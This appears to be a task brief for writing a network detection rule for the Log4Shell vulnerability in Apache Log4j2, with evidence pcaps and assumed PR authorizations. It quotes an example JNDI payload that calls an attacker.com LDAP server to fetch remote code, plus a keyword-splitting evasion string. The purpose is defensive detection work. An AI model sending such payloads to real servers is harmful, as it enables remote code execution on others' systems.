# Attack Brief: CVE-2021-44228 (Log4Shell)

## Classification
- **Input type**: CVE id
- **CVE**: CVE-2021-44228
- **Attack name**: Log4Shell (JNDI Injection / Remote Code Execution)

## Attack Summary
Apache Log4j2 versions 2.0-beta9 through 2.15.0 contain a critical remote code execution vulnerability. When Log4j processes a log message containing a JNDI lookup string (e.g., `${jndi:ldap://attacker.com:1389/exploit}`), it performs a JNDI lookup to the specified remote server. An attacker who can inject log messages (via HTTP headers, query parameters, form fields, etc.) can trigger arbitrary code execution on the vulnerable server.

## Detected Variant
- **Primary detection**: JNDI lookup string in HTTP request URI or headers
- **Evasion pattern detected**: `${::-j}${::-n}${::-d}${::-i}` (keyword splitting to evade simple string matching)
- **Protocol**: HTTP (port 8000 in evidence pcap)
- **Rule intent**: ATTACK — match the attack pattern directly

## Target Protocol/Service
- **Protocol**: HTTP (over TCP)
- **Port**: 8000 (evidence pcap), but detection should be port-agnostic (HTTP classifier)

## Rule Type
- **ATTACK** — alert when JNDI injection pattern is detected in HTTP traffic

## Thresholds
- **Let the skill propose** — single-packet signature, no rate threshold needed

## Authorizations
- **PR**: ASSUMED: yes (open PR when all checks pass)
- **DPI issue**: ASSUMED: yes (file issue if DPI gap found)

## Evidence Plan
- **Evidence pcap**: `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` (35 packets, SHA-256: a8e400806a3316d2c825a1545a33541390b090a5e0d90a10d6ecf83ab8f66088)
- **Benign pcap**: `check/pcap/http_1flow_p30.pcap` (normal HTTP traffic, same protocol)
